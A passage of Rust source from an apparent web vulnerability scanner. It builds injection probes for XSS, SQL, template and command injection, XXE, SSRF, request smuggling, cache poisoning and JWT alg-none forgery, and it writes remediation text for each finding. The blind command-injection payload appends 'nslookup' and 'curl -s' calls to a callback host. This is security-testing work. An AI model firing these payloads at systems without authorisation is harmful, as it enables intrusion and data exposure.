            return 0;
        };
        self.checks.extend(checks.iter().copied());
        let host = parsed.host_str().unwrap_or_default().to_ascii_lowercase();
        let mut points = points(&request);
        points.retain(|p| {
            !p.place.server_side()
                || self
                    .shared_points
                    .insert((host.clone(), format!("{}:{}", p.place.as_str(), p.name)))
        });
        let line =
            String::from_utf8_lossy(request.split(|&b| b == b'\n').next().unwrap_or_default())
                .trim()
                .to_string();
        let base = Arc::new(Base {
            exchange,
            target: parsed.origin().ascii_serialization(),
            host: parsed.host_str().unwrap_or_default().to_ascii_lowercase(),
            location: format!(
                "{} {}",
                method.to_ascii_uppercase(),
                path_template(parsed.path())
            ),
            baseline_status: baseline.and_then(status_of),
            baseline: baseline.map(response_text).unwrap_or_default(),
            cached: baseline.is_some_and(looks_cached),
            request,
        });
        let method = method.to_ascii_uppercase();
        if method == "GET" {
            if self.revisits.len() < MAX_REVISITS
                && !NOT_REVISITED.is_match(parsed.path())
                && self.revisit_lines.insert(line)
            {
                self.revisits.push(Arc::clone(&base));
            }
        } else if !matches!(method.as_str(), "HEAD" | "OPTIONS")
            && !crate::graphql::is_graphql_read(&base.request)
        {
            for point in &points {
                if self.stores.len() < MAX_STORE_POINTS && !matches!(point.place, Place::Path(_)) {
                    self.stores.push((Arc::clone(&base), point.clone()));
                }
            }
        }
        for point in &points {
            let server_side = point.place.server_side();
            let probe = |check: &'static str, step: Step| Probe {
                base: Arc::clone(&base),
                point: point.clone(),
                check,
                step,
            };
            if checks.contains("reflected-xss") && !server_side {
                let marker = format!("kr{}{}", self.token, self.next_id);
                self.push(probe("reflected-xss", Step::Xss { marker }));
            }
            if checks.contains("sql-injection-error") {
                self.push(probe("sql-injection-error", Step::SqlQuote));
            }
            if checks.contains("sql-injection-boolean") {
                // A number may still be quoted in the query, so it gets
                // both forms.
                if point.value.parse::<i64>().is_ok() {
                    self.push(probe(
                        "sql-injection-boolean",
                        Step::BoolTrue {
                            round: 0,
                            numeric: true,
                        },
                    ));
                }
                self.push(probe(
                    "sql-injection-boolean",
                    Step::BoolTrue {
                        round: 0,
                        numeric: false,
                    },
                ));
            }
            if checks.contains("sql-injection-time") {
                let numeric = point.value.parse::<i64>().is_ok();
                for (payload, (_, _, numbers_only)) in SLEEPS.iter().enumerate() {
                    if *numbers_only && !numeric {
                        continue;
                    }
                    self.push(probe(
                        "sql-injection-time",
                        Step::Sleep {
                            payload,
                            phase: 0,
                            slow_ms: 0,
                            quick_ms: 0,
                        },
                    ));
                }
            }
            if checks.contains("path-traversal")
                && point.place != Place::Header
                && (FILE_PARAM.is_match(&point.name)
                    || point.value.contains('.')
                    || point.value.contains('/'))
            {
                for index in 0..TRAVERSALS.len() {
                    self.push(probe("path-traversal", Step::Traversal { index }));
                }
            }
            if checks.contains("open-redirect")
                && !server_side
                && (REDIRECT_PARAM.is_match(&point.name)
                    || point.value.starts_with("http")
                    || point.value.starts_with('/'))
            {
                for variant in 0..REDIRECTS {
                    if redirect_value(&point.value, variant).is_some() {
                        self.push(probe("open-redirect", Step::Redirect { variant }));
                    }
                }
            }
            if checks.contains("template-injection") {
                for syntax in TEMPLATES {
                    self.push(probe(
                        "template-injection",
                        Step::Template {
                            syntax,
                            round: 0,
                            first: None,
                        },
                    ));
                }
            }
            if self.callbacks.is_some()
                && checks.contains("ssrf")
                && (URL_PARAM.is_match(&point.name)
                    || FILE_PARAM.is_match(&point.name)
                    || point.value.contains("://")
                    || point.value.starts_with("www."))
            {
                let id = krypton_oast::new_id();
                self.push(probe("ssrf", Step::Blind { id, separator: "" }));
            }
            if self.callbacks.is_some() && checks.contains("command-injection-blind") {
                for separator in BLIND_SHELLS {
                    let id = krypton_oast::new_id();
                    self.push(probe(
                        "command-injection-blind",
                        Step::Blind { id, separator },
                    ));
                }
            }
            if checks.contains("command-injection") {
                for separator in SHELLS {
                    self.push(probe(
                        "command-injection",
                        Step::Command {
                            separator,
                            round: 0,
                            first: None,
                        },
                    ));
                }
            }
            if point.place == Place::Xml(1) && checks.contains("xxe") {
                for index in 0..XXE_FILES.len() {
                    self.push(probe("xxe", Step::Xxe { index }));
                }
                if self.callbacks.is_some() {
                    let id = krypton_oast::new_id();
                    self.push(probe(
                        "xxe",
                        Step::Blind {
                            id,
                            separator: "xxe",
                        },
                    ));
                }
            }
        }
        let mut extra = 0;
        if checks.contains("host-header-injection") {
            extra += 1;
            self.push(Probe {
                base: Arc::clone(&base),
                point: Point {
                    place: Place::Header,
                    name: "X-Forwarded-Host".into(),
                    value: String::new(),
                },
                check: "host-header-injection",
                step: Step::HostHeader,
            });
        }
        if checks.contains("web-cache-poisoning") && method == "GET" && base.cached {
            for header in UNKEYED_HEADERS {
                extra += 1;
                let buster = format!("kcb{}{}", self.token, self.next_id);
                self.push(Probe {
                    base: Arc::clone(&base),
                    point: Point {
                        place: Place::Header,
                        name: (*header).to_string(),
                        value: String::new(),
                    },
                    check: "web-cache-poisoning",
                    step: Step::CachePoison { buster, phase: 0 },
                });
            }
        }
        if checks.contains("request-smuggling") && self.smuggle_origins.insert(base.target.clone())
        {
            extra += 1;
            self.push(Probe {
                base: Arc::clone(&base),
                point: Point {
                    place: Place::Header,
                    name: "Transfer-Encoding".into(),
                    value: String::new(),
                },
                check: "request-smuggling",
                step: Step::Smuggle {
                    variant: 0,
                    phase: 0,
                    first_ms: 0,
                },
            });
        }
        if checks.contains("jwt-signature")
            && base.baseline_status.is_some_and(|s| s < 400)
            && let Some(point) = jwt_point(&base.request)
        {
            let tested = self.jwt_requests.entry(base.host.clone()).or_default();
            if *tested < MAX_JWT_REQUESTS {
                *tested += 1;
                extra += 1;
                self.push(Probe {
                    base: Arc::clone(&base),
                    point,
                    check: "jwt-signature",
                    step: Step::Jwt(JwtStep::BadSignature),
                });
            }
        }
        points.len() + extra
    }

    /// The value a probe puts in its point.
    fn value(&self, probe: &Probe) -> String {
        let original = &probe.point.value;
        match &probe.step {
            Step::Xss { marker } => format!("{original}{marker}<x\"'>"),
            Step::SqlQuote => format!("{original}'"),
            Step::SqlEscaped { .. } | Step::QuoteEven { .. } => format!("{original}''"),
            Step::QuoteOdd { .. } => format!("{original}'''"),
            Step::BoolTrue { numeric: true, .. } => format!("{original} AND 1=1"),
            Step::BoolFalse { numeric: true, .. } => format!("{original} AND 1=2"),
            Step::BoolTrue { .. } => format!("{original}' AND '1'='1"),
            Step::BoolFalse { .. } => format!("{original}' AND '1'='2"),
            Step::Traversal { index } => TRAVERSALS[*index].to_string(),
            Step::Redirect { variant } => redirect_value(original, *variant).unwrap_or_default(),
            Step::Sleep { payload, phase, .. } => SLEEPS[*payload]
                .1
                .replace("{o}", original)
                .replace("{n}", &DELAYS[*phase].to_string()),
            Step::Store { value, .. } => value.clone(),
            Step::Xxe { index } => XXE_FILES[*index].to_string(),
            Step::HostHeader => HOST_PROBE.to_string(),
            Step::CachePoison { buster, phase } => {
                if *phase == 0 {
                    format!("{HOST_PROBE} on ?krypton-cb={buster}")
                } else {
                    format!("no header on ?krypton-cb={buster}")
                }
            }
            Step::Smuggle { variant, phase, .. } => {
                let (kind, te, length, _) = SMUGGLES[*variant];
                if *phase == 1 {
                    "a well-formed request".to_string()
                } else {
                    format!(
                        "{kind}: {} with Content-Length: {length}",
                        te.replace('\t', "<tab>")
                    )
                }
            }
            Step::Jwt(step) => {
                let Some(token) = JWT.find(original) else {
                    return original.clone();
                };
                let token = token.as_str();
                let mut parts = token.splitn(3, '.');
                let (_, payload, signature) = (
                    parts.next().unwrap_or_default(),
                    parts.next().unwrap_or_default(),
                    parts.next().unwrap_or_default(),
                );
                let changed = match step {
                    JwtStep::BadSignature => {
                        let flipped: String = signature.chars().rev().collect();
                        let flipped = if flipped == signature {
                            format!("A{}", &signature[1.min(signature.len())..])
                        } else {
                            flipped
                        };
                        token.replacen(signature, &flipped, 1)
                    }
                    JwtStep::NoneAlg => format!("{NONE_HEADER}.{payload}."),
                    JwtStep::Garbage { .. } => "krypton-not-a-token".to_string(),
                };
                original.replacen(token, &changed, 1)
            }
            Step::Revisit => String::new(),
            Step::Template { syntax, round, .. } => {
                let (a, b, _) = product(*round);
                let expr = syntax
                    .replace('A', &a.to_string())
                    .replace('B', &b.to_string());
                format!("{original}kr{expr}kr")
            }
            Step::Command {
                separator, round, ..
            } => {
                let (a, b, _) = product(*round);
                format!("{original}{separator}echo kr$(({a}*{b}))kr")
            }
            Step::Blind { id, separator } => {
                let Some(target) = &self.callbacks else {
                    return original.clone();
                };
                let url = target.url(id);
                if separator.is_empty() {
                    return url;
                }
                let command = match target.name(id) {
                    Some(name) => format!("nslookup {name};curl -s {url}"),
                    None => format!("curl -s {url}"),
                };
                match *separator {
                    "$(" => format!("{original}$({command})"),
                    "`" => format!("{original}`{command}`"),
                    _ => format!("{original}{separator}{command}"),
                }
            }
        }
    }

    fn report(&mut self, probe: &Probe, exchange: Option<ExchangeId>, found: Found) {
        if !self.reported.insert(report_key(probe, probe.check)) {
            return;
        }
        let sighting = sighting(probe, exchange, found);
        if let Err(e) = self.store.record_finding(&sighting) {
            warn!("could not record a finding: {e}");
        }
    }

    /// Keeps a blind probe so a callback with its id can be matched to it.
    fn register(&self, probe: &Probe, id: &str, value: &str) {
        let place = format!(
            "{} parameter `{}`",
            probe.point.place.as_str(),
            probe.point.name
        );
        let found = if probe.check == "xxe" {
            Found {
                title: "XML external entity (blind)".into(),
                severity: Severity::High,
                confidence: Confidence::Certain,
                description: "An external entity declared in this request's XML body made the \
                server fetch the callback address, so its XML parser resolves external \
                entities. That can read local files and reach internal hosts."
                    .into(),
                remediation: "Turn off DTDs and external entities in the XML parser.",
                look_for: format!("The callback server hears from the application with `{id}`."),
                evidence: vec![(None, "request", value.to_string())],
            }
        } else if probe.check == "ssrf" {
            Found {
                title: "Server-side request forgery".into(),
                severity: Severity::High,
                confidence: Confidence::Certain,
                description: "The application contacted the callback server at an address given \
                in this parameter. An attacker can make the server reach internal services, \
                cloud metadata endpoints and other hosts it can see."
                    .into(),
                remediation: "Fetch only from a fixed list of allowed hosts; resolve the name \
                and refuse private, loopback and link-local addresses before connecting.",
                look_for: format!("The callback server hears from the application with `{id}`."),
                evidence: vec![(None, "request", value.to_string())],
            }
        } else {
            Found {
                title: "OS command injection (blind)".into(),
                severity: Severity::Critical,
                confidence: Confidence::Certain,
                description: "A command appended to this parameter reached the callback server, \
                so the value is run by a shell on the server even though the output is not \
                shown."
                    .into(),
                remediation: "Do not pass user input to a shell; call programs with an argument \
                list and validate input against an allow list.",
                look_for: format!("The callback server hears from the application with `{id}`."),
                evidence: vec![(None, "request", value.to_string())],
            }
        };
        let callback = CallbackProbe {
            id: id.to_string(),
            sighting: sighting(probe, None, found),
            sent_at: OffsetDateTime::now_utc(),
        };
        if let Err(e) = self.store.add_callback_probe(&callback) {
            warn!("could not keep a callback probe ({place}): {e}");
        }
    }

    fn done(&self, probe: &Probe) -> bool {
        if self.reported.contains(&report_key(probe, probe.check)) {
            return true;
        }
        if probe.check == "host-header-injection"
            && self.host_header_hosts.contains(&probe.base.host)
        {
            return true;
        }
        if probe.check == "web-cache-poisoning" && self.cache_hosts.contains(&probe.base.host) {
            return true;
        }
        // Once a parameter is shown to be injectable, the slow probes
        // would only say it again.
        probe.check == "sql-injection-time"
            && ["sql-injection-error", "sql-injection-boolean"]
                .iter()
                .any(|check| self.reported.contains(&report_key(probe, check)))
    }

    /// Starts the next stage after the probes: a round of stored values,
    /// then a round of fetching pages again to find them. Returns false
    /// when there is nothing left to do.
    fn next_stage(&mut self) -> bool {
        while self.stage < 2 + 2 * TEMPLATES.len() {
            self.stage += 1;
            let before = self.queue.len();
            if self.stage % 2 == 1 {
                self.answers.clear();
                let round = self.stage / 2;
                let wanted = if round == 0 {
                    "stored-xss"
                } else {
                    "stored-template-injection"
                };
                if self.checks.contains(wanted) {
                    self.queue_stores(round);
                }
            } else {
                let round = self.stage / 2 - 1;
                let looking = if round == 0 {
                    self.checks.contains("stored-xss") && !self.left.is_empty()
                } else {
                    !self.answers.is_empty()
                };
                if looking {
                    for base in self.revisits.clone() {
                        self.push(Probe {
                            base,
                            point: Point {
                                place: Place::Query,
                                name: String::new(),
                                value: String::new(),
                            },
                            check: "revisit",
                            step: Step::Revisit,
                        });
                    }
                }
            }
            if self.queue.len() > before {
                return true;
            }
        }
        false
    }

    /// One stored value for every parameter of the requests that change
    /// data: a cross-site scripting marker in round 0, a template
    /// expression with its own answer after that.
    fn queue_stores(&mut self, round: usize) {
        for (base, point) in self.stores.clone() {
            self.stored += 1;
            let (key, value) = if round == 0 {
                let key = format!("kr{}s{}", self.token, self.stored);
                let value = format!("{}{key}<x\"'>", point.value);
                (key, value)
            } else {
                let b = 100_003 + self.stored;
                let expr = TEMPLATES[round - 1]
                    .replace('A', "7")
                    .replace('B', &b.to_string());
                let answer = (7 * b).to_string();
                self.answers.push(answer.clone());
                (answer, expr)
            };
            self.left.insert(
                key.clone(),
                Left {
                    base: Arc::clone(&base),
                    point: point.clone(),
                    value: value.clone(),
                    exchange: None,
                },
            );
            let check = if round == 0 {
                "stored-xss"
            } else {
                "stored-template-injection"
            };
            self.push(Probe {
                base,
                point,
                check,
                step: Step::Store { key, value },
            });
        }
    }
}

impl ScanWork {
    /// Reports the stored values a page fetched again shows: markers from
    /// cross-site scripting probes unencoded in HTML, and the answers of
    /// stored template expressions the page did not have before.
    fn look_for_stored(
        &mut self,
        page: &Base,
        exchange: Option<ExchangeId>,
        response: &[u8],
        text: &str,
    ) {
        let mut found: Vec<(&'static str, String, String)> = Vec::new();
        if media(response).contains("html") {
            for m in self.marker.find_iter(text) {
                let key = m.as_str().trim_end_matches("<x").to_string();
                found.push(("stored-xss", key, m.as_str().to_string()));
            }
        }
        for answer in &self.answers {
            if contains_number(text, answer) && !contains_number(&page.baseline, answer) {
                found.push(("stored-template-injection", answer.clone(), answer.clone()));
            }
        }
        for (check, key, shown) in found {
            let Some(left) = self.left.get(&key) else {
                continue;
            };
            let origin = Probe {
                base: Arc::clone(&left.base),
                point: left.point.clone(),
                check,
                step: Step::Revisit,
            };
            let (stored_at, value) = (left.exchange, left.value.clone());
            let found = if check == "stored-xss" {
                Found {
                    title: "Stored cross-site scripting".into(),
                    severity: Severity::High,
                    confidence: Confidence::Firm,
                    description: format!(
                        "A value containing `<` sent in this parameter was kept by the \
                         application and later shown unencoded on {}, so a script stored \
                         once runs for everyone who opens that page.",
                        page.location
                    ),
                    remediation: "Encode stored values for the context they are written into \
                    when showing them, and add a Content-Security-Policy.",
                    look_for: format!("Open {} and look for `{shown}` unencoded.", page.location),
                    evidence: vec![
                        (stored_at, "request", value),
                        (exchange, "response", around(text, &shown)),
                    ],
                }
            } else {
                Found {
                    title: "Stored server-side template injection".into(),
                    severity: Severity::High,
                    confidence: Confidence::Firm,
                    description: format!(
                        "A template expression sent in this parameter was kept and later \
                         evaluated when {} showed it: the page has its answer, {shown}, \
                         which it did not have before. Template injection often leads to \
                         running code on the server.",
                        page.location
                    ),
                    remediation: "Never build templates from stored user input; pass it to \
                    templates as data.",
                    look_for: format!("Open {} and look for `{shown}`.", page.location),
                    evidence: vec![
                        (stored_at, "request", value),
                        (exchange, "response", around(text, &shown)),
                    ],
                }
            };
            self.report(&origin, exchange, found);
        }
    }
}

impl ScanWork {
    /// Judges a smuggling probe by its time: a back end left waiting
    /// answers slowly or not at all, a well-formed control answers fast.
    fn smuggle_result(
        &mut self,
        probe: &Probe,
        result: &JobResult,
        variant: usize,
        phase: u8,
        first_ms: u64,
    ) {
        let ms = result.duration_ms.unwrap_or(0);
        let timed_out = result
            .error
            .as_deref()
            .is_some_and(|e| e.contains("timed out") || e.contains("timeout"));
        let slow = timed_out || ms >= SLOW_MS;
        match phase {
            0 if slow => self.follow(
                probe,
                Step::Smuggle {
                    variant,
                    phase: 1,
                    first_ms: ms,
                },
            ),
            0 => {
                // Quick: this way of disagreeing is not there. The TE.CL
                // probe follows only once every CL.TE one was quick.
                if variant + 1 < SMUGGLES.len() {
                    self.follow(
                        probe,
                        Step::Smuggle {
                            variant: variant + 1,
                            phase: 0,
                            first_ms: 0,
                        },
                    );
                }
            }
            1 if !slow && ms <= QUICK_MS && result.error.is_none() => self.follow(
                probe,
                Step::Smuggle {
                    variant,
                    phase: 2,
                    first_ms,
                },
            ),
            2 if slow => {
                let (kind, te, length, _) = SMUGGLES[variant];
                let te = te.replace('\t', "<tab>");
                let (front, back) = if kind == "CL.TE" {
                    ("Content-Length", "Transfer-Encoding")
                } else {
                    ("Transfer-Encoding", "Content-Length")
                };
                self.report(
                    probe,
                    result.exchange,
                    Found {
                        title: format!("HTTP request smuggling ({kind})"),
                        severity: Severity::High,
                        confidence: Confidence::Firm,
                        description: format!(
                            "A request with both `{te}` and `Content-Length: {length}` left \
                             the server waiting twice ({first_ms} ms and {ms} ms), while a \
                             well-formed one was answered at once. The front end reads the \
                             body by {front} and the back end by {back}, so one request can \
                             be made to carry the start of another: other users' requests \
                             can be captured or answered with an attacker's."
                        ),
                        remediation: "Make the front end reject requests with both \
                        Content-Length and Transfer-Encoding, normalise them before \
                        forwarding, or use HTTP/2 to the back end.",
                        look_for: "Send the probe twice and a normal request between: the \
                        probes hang, the normal request does not."
                            .into(),
                        evidence: vec![(
                            result.exchange,
                            "request",
                            format!("{kind}: {te} with Content-Length: {length}"),
                        )],
                    },
                );
            }
            _ => {}
        }
    }
}

/// Whether a response came through a cache or says it may be kept by one.
fn looks_cached(response: &[u8]) -> bool {
    let (headers, _) = split_message(response);
    CACHE_SIGNS
        .iter()
        .any(|name| header_values(headers, name).next().is_some())
        || header_values(headers, "via").any(|v| {
            let v = v.to_ascii_lowercase();
            v.contains("cache") || v.contains("varnish") || v.contains("cloudfront")
        })
        || header_values(headers, "cache-control").any(|v| {
            let v = v.to_ascii_lowercase();
            (v.contains("public") || v.contains("s-maxage"))
                && !v.contains("no-store")
                && !v.contains("private")
        })
}

/// The request with a query parameter of its own added, so the cache
/// keeps the probe's answer apart from every other.
fn with_buster(request: &[u8], buster: &str) -> Vec<u8> {
    let line_end = request
        .iter()
        .position(|&b| b == b'\n')
        .map_or(request.len(), |i| i + 1);
    let line = String::from_utf8_lossy(&request[..line_end]).into_owned();
    let mut parts: Vec<String> = line.trim_end().split(' ').map(str::to_string).collect();
    if let Some(target) = parts.get_mut(1) {
        let joiner = if target.contains('?') { '&' } else { '?' };
        target.push_str(&format!("{joiner}krypton-cb={buster}"));
    }
    let ending = if line.ends_with("\r\n") { "\r\n" } else { "\n" };
    let mut out = format!("{}{ending}", parts.join(" ")).into_bytes();
    out.extend_from_slice(&request[line_end..]);
    out
}

/// A POST to the request's path with its headers, the body framing
/// replaced: `SMUGGLES[variant]`, or a well-formed body when `None`.
fn smuggle_request(request: &[u8], variant: Option<usize>) -> Vec<u8> {
    let head_end = find_head_end(request).unwrap_or(request.len());
    let head = String::from_utf8_lossy(&request[..head_end]);
    let mut lines = head.lines();
    let start = lines.next().unwrap_or_default();
    let target = start.split(' ').nth(1).unwrap_or("/");
    let path = match target.split_once("://") {
        Some((_, rest)) => rest.find('/').map_or("/", |i| &rest[i..]),
        None => target,
    };
    let mut out = format!("POST {path} HTTP/1.1\r\n");
    for line in lines {
        let name = line
            .split(':')
            .next()
            .unwrap_or_default()
            .trim()
            .to_ascii_lowercase();
        if line.trim().is_empty()
            || matches!(
                name.as_str(),
                "content-length" | "transfer-encoding" | "content-type" | "connection"
            )
        {
            continue;
        }
        out.push_str(line);
        out.push_str("\r\n");
    }
    out.push_str("Content-Type: application/x-www-form-urlencoded\r\n");
    match variant {
        Some(v) => {
            let (_, te, length, body) = SMUGGLES[v];
            out.push_str(&format!("Content-Length: {length}\r\n{te}\r\n\r\n{body}"));
        }
        None => out.push_str("Content-Length: 3\r\n\r\nx=1"),
    }
    out.into_bytes()
}

/// Whether a request is an OAuth authorization request.
fn is_oauth_authorization(request: &[u8]) -> bool {
    let line = String::from_utf8_lossy(request.split(|&b| b == b'\n').next().unwrap_or_default())
        .into_owned();
    line.contains("response_type=") && line.contains("client_id=")
}

/// What a report is known by: one per check, request and parameter.
fn report_key(probe: &Probe, check: &str) -> (String, ExchangeId, String) {
    (
        check.to_string(),
        probe.base.exchange,
        format!("{}:{}", probe.point.place.as_str(), probe.point.name),
    )
}

/// The finding a probe proved, as a sighting.
fn sighting(probe: &Probe, exchange: Option<ExchangeId>, found: Found) -> Sighting {
    let place = format!(
        "{} parameter `{}`",
        probe.point.place.as_str(),
        probe.point.name
    );
    let mut evidence: Vec<Evidence> = found
        .evidence
        .into_iter()
        .map(|(exchange, part, snippet)| Evidence {
            exchange,
            part: part.to_string(),
            snippet: snippet.chars().take(300).collect(),
        })
        .collect();
    if evidence.is_empty() {
        evidence.push(Evidence {
            exchange,
            part: "response".into(),
            snippet: found.title.clone(),
        });
    }
    let mut reproduction = vec![format!(
        "Send the request of exchange {} again with the {place} set to the probe shown in \
             the evidence (`krypton replay` on the evidence exchange sends it unchanged).",
        probe.base.exchange
    )];
    reproduction.push(found.look_for);
    Sighting {
        check: probe.check.to_string(),
        title: format!("{} in {place}", found.title),
        severity: found.severity,
        confidence: found.confidence,
        host: probe.base.host.clone(),
        location: probe.base.location.clone(),
        detail: format!("{}:{}", probe.point.place.as_str(), probe.point.name),
        description: found.description,
        remediation: found.remediation.to_string(),
        reproduction,
        evidence,
    }
}

/// What a check proved.
struct Found {
    title: String,
    severity: Severity,
    confidence: Confidence,
    description: String,
    remediation: &'static str,
    look_for: String,
    evidence: Vec<(Option<ExchangeId>, &'static str, String)>,
}

impl JobWork for ScanWork {
    fn next(&mut self) -> Option<Planned> {
        loop {
            let Some((id, probe)) = self.queue.pop_front() else {
                // Stored values are only looked for once every probe that
                // could leave one has come back.
                if self.waiting.is_empty() && self.next_stage() {
                    continue;
                }
                return None;
            };
            if self.done(&probe) {
                continue;
            }
            let value = self.value(&probe);
            // A line break in a header would start a new header.
            if probe.point.place.server_side() && value.contains(['\r', '\n']) {
                continue;
            }
            if let Step::Blind { id, .. } = &probe.step {
                self.register(&probe, id, &value);
                self.blind_sent.fetch_add(1, Ordering::Relaxed);
            }
            let request = match &probe.step {
                Step::Revisit => probe.base.request.clone(),
                Step::CachePoison { buster, phase } => {
                    let busted = with_buster(&probe.base.request, buster);
                    if *phase == 0 {
                        inject(&busted, &probe.point, HOST_PROBE)
                    } else {
                        busted
                    }
                }
                Step::Smuggle { variant, phase, .. } => {
                    smuggle_request(&probe.base.request, (*phase != 1).then_some(*variant))
                }
                Step::Xxe { .. }
                | Step::Blind {
                    separator: "xxe", ..
                } => {
                    let Place::Xml(n) = probe.point.place else {
                        continue;
                    };
                    let head_end =
                        find_head_end(&probe.base.request).unwrap_or(probe.base.request.len());
                    let body = String::from_utf8_lossy(&probe.base.request[head_end..]);
                    match with_entity(&body, n, &value) {
                        Some(body) => with_body(&probe.base.request, &body),
                        None => continue,
                    }
                }
                _ => inject(&probe.base.request, &probe.point, &value),
            };
            // A role would put its own token back over the probe's.
            let role = if matches!(probe.step, Step::Jwt(_)) {
                None
            } else {
                self.role.clone()
            };
            let planned = Planned {
                target: probe.base.target.clone(),
                request,
                payloads: vec![
                    id.to_string(),
                    probe.check.to_string(),
                    probe.point.name.clone(),
                    value,
                ],
                role,
                inspect: None,
            };
            self.waiting.insert(id, probe);
            self.sent += 1;
            return Some(planned);
        }
    }

    fn total(&self) -> u64 {
        self.sent + u64::try_from(self.queue.len()).unwrap_or(u64::MAX)
    }

    fn inspector(&self) -> Inspector {
        Arc::new(|_| (Vec::new(), Vec::new()))
    }

    fn finished(&mut self, result: &mut JobResult, _url: &str, response: &[u8]) {
        let Some(probe) = result
            .payloads
            .first()
            .and_then(|id| id.parse::<u64>().ok())
            .and_then(|id| self.waiting.remove(&id))
        else {
            return;
        };
        if self.done(&probe) {
            return;
        }
        // A probe that got no response proves nothing either way: an
        // empty answer would read as "the error went away" or "the page
        // changed". Blind probes only need to have been sent.
        if let Step::Smuggle {
            variant,
            phase,
            first_ms,
        } = probe.step
        {
            self.smuggle_result(&probe, result, variant, phase, first_ms);
            return;
        }
        let blind = matches!(probe.step, Step::Blind { .. });
        if !blind && (result.error.is_some() || response.is_empty()) {
            return;
        }
        let value = result.payloads.get(3).cloned().unwrap_or_default();
        let exchange = result.exchange;
        let status = status_of(response);
        let text = response_text(response);
        let base = Arc::clone(&probe.base);
        match probe.step.clone() {
            Step::Blind { id, .. } => {
                if let Some(exchange) = exchange
                    && let Err(e) = self.store.set_callback_exchange(&id, exchange)
                {
                    warn!("could not update a callback probe: {e}");
                }
            }
            Step::Xxe { index } => {
                for (sign, file) in FILE_SIGNS {
                    if text.contains(sign) && !base.baseline.contains(sign) {
                        self.report(
                            &probe,
                            exchange,
                            Found {
                                title: "XML external entity".into(),
                                severity: Severity::High,
                                confidence: Confidence::Certain,
                                description: format!(
                                    "An external entity pointed at {} and placed in this \
                                     element returned the contents of {file}. The XML parser \
                                     resolves external entities, which reads files and can \
                                     reach internal hosts.",
                                    XXE_FILES[index]
                                ),
                                remediation: "Turn off DTDs and external entities in the XML \
                                parser.",
                                look_for: format!("Look for `{sign}` in the response."),
                                evidence: vec![
                                    (exchange, "request", value.clone()),
                                    (exchange, "response", around(&text, sign)),
                                ],
                            },
                        );
                        break;
                    }
                }
            }
            // Judged above, by time, before the response is looked at.
            Step::Smuggle { .. } => {}
            Step::CachePoison { buster, phase } => {
                let (headers, _) = split_message(response);
                let shown = text.contains(HOST_PROBE)
                    || header_values(headers, "location").any(|l| l.contains(HOST_PROBE));
                if !shown || base.baseline.contains(HOST_PROBE) {
                    return;
                }
                if phase == 0 {
                    self.follow(&probe, Step::CachePoison { buster, phase: 1 });
                } else {
                    self.cache_hosts.insert(base.host.clone());
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "Web cache poisoning".into(),
                            severity: Severity::High,
                            confidence: Confidence::Certain,
                            description: format!(
                                "A response built from the {} header, which the cache leaves \
                                 out of its key, was kept and served to a later request without \
                                 the header. Anyone can poison a page this way for everyone \
                                 who loads it while it is cached. The probes used a query \
                                 parameter of their own, so only that copy was poisoned.",
                                probe.point.name
                            ),
                            remediation: "Do not build responses from headers the cache does \
                            not key on, or add them to the cache key; drop forwarding headers \
                            that do not come from your own proxies.",
                            look_for: format!(
                                "Request ?krypton-cb={buster} with {}: {HOST_PROBE}, then again \
                                 without it, and look for {HOST_PROBE}.",
                                probe.point.name
                            ),
                            evidence: vec![
                                (exchange, "request", value),
                                (exchange, "response", around(&text, HOST_PROBE)),
                            ],
                        },
                    );
                }
            }
            Step::HostHeader => {
                let (headers, _) = split_message(response);
                let location = header_values(headers, "location")
                    .next()
                    .unwrap_or_default();
                let sign = format!("//{HOST_PROBE}");
                let in_location = location.contains(HOST_PROBE);
                if (in_location || text.contains(&sign)) && !base.baseline.contains(HOST_PROBE) {
                    self.host_header_hosts.insert(base.host.clone());
                    let shown = if in_location {
                        format!("Location: {location}")
                    } else {
                        around(&text, &sign)
                    };
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "Host header injection".into(),
                            severity: Severity::Medium,
                            confidence: Confidence::Firm,
                            description: "The application builds addresses from the \
                            X-Forwarded-Host header. Where a cache keeps such a response, or \
                            an email such as a password reset link is built this way, an \
                            attacker can point users at a host of their own."
                                .into(),
                            remediation: "Build absolute addresses from a configured host \
                            name, and trust forwarding headers only from your own proxies.",
                            look_for: format!(
                                "Look for `{HOST_PROBE}` in an address in the response."
                            ),
                            evidence: vec![
                                (
                                    exchange,
                                    "request",
                                    format!("X-Forwarded-Host: {HOST_PROBE}"),
                                ),
                                (exchange, "response", shown),
                            ],
                        },
                    );
                }
            }
            Step::Jwt(step) => {
                let accepted = status.is_some_and(|s| s < 400)
                    && alike(
                        status,
                        text.len(),
                        base.baseline_status,
                        base.baseline.len(),
                    );
                match step {
                    JwtStep::BadSignature if accepted => {
                        self.follow(
                            &probe,
                            Step::Jwt(JwtStep::Garbage {
                                none: false,
                                accepted: exchange,
                            }),
                        );
                    }
                    JwtStep::BadSignature => self.follow(&probe, Step::Jwt(JwtStep::NoneAlg)),
                    JwtStep::NoneAlg if accepted => {
                        self.follow(
                            &probe,
                            Step::Jwt(JwtStep::Garbage {
                                none: true,
                                accepted: exchange,
                            }),
                        );
                    }
                    JwtStep::Garbage {
                        none,
                        accepted: accepted_by,
                    } if !accepted => {
                        let (title, description) = if none {
                            (
                                "JWT with alg none accepted",
                                "The token was accepted with `alg: none` and no signature, \
                                 while a request with no valid token was refused. Anyone \
                                 can write a token with any claims, such as another user's \
                                 id or an admin role.",
                            )
                        } else {
                            (
                                "JWT signature not verified",
                                "The token was accepted with its signature changed, while \
                                 a request with no valid token was refused. The server reads \
                                 the claims without checking the signature, so anyone can \
                                 change them.",
                            )
                        };
                        self.report(
                            &probe,
                            exchange,
                            Found {
                                title: title.into(),
                                severity: Severity::Critical,
                                confidence: Confidence::Firm,
                                description: description.into(),
                                remediation: "Verify every token's signature with a fixed \
                                algorithm and key, and refuse `alg: none`.",
                                look_for: "Compare the responses to the changed token, to the \
                                original, and to a request with no valid token."
                                    .into(),
                                evidence: vec![
                                    (
                                        accepted_by,
                                        "response",
                                        if none {
                                            "accepted with alg none and no signature".into()
                                        } else {
                                            "accepted with its signature changed".into()
                                        },
                                    ),
                                    (exchange, "response", format!("refused with {value}")),
                                ],
                            },
                        );
                    }
                    _ => {}
                }
            }
            Step::Store { key, .. } => {
                if let Some(left) = self.left.get_mut(key.as_str()) {
                    left.exchange = exchange;
                }
            }
            Step::Revisit => self.look_for_stored(&base, exchange, response, &text),
            Step::Sleep {
                payload,
                phase,
                slow_ms,
                quick_ms,
            } => {
                let Some(ms) = result.duration_ms else {
                    return;
                };
                match phase {
